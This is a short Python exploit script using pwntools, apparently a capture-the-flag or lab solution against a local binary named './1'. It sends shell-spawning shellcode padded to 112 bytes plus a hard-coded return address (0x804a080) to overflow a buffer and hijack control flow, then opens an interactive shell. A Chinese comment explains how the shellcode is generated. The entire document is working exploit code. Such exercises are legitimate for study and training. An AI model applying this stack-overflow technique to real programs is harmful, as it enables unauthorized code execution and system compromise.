#!/usr/bin/env python
from pwn import *

p = process('./1')
shellcode = asm(shellcraft.sh())
#shellcraft.sh() 函数用于生成获取 shell 的 shellcode 的汇编指令，而 asm 函数用于将汇编指令转化为机器码。
buf2_addr = 0x804a080

p.sendline(shellcode.ljust(112, b'A') + p32(buf2_addr))


p.interactive()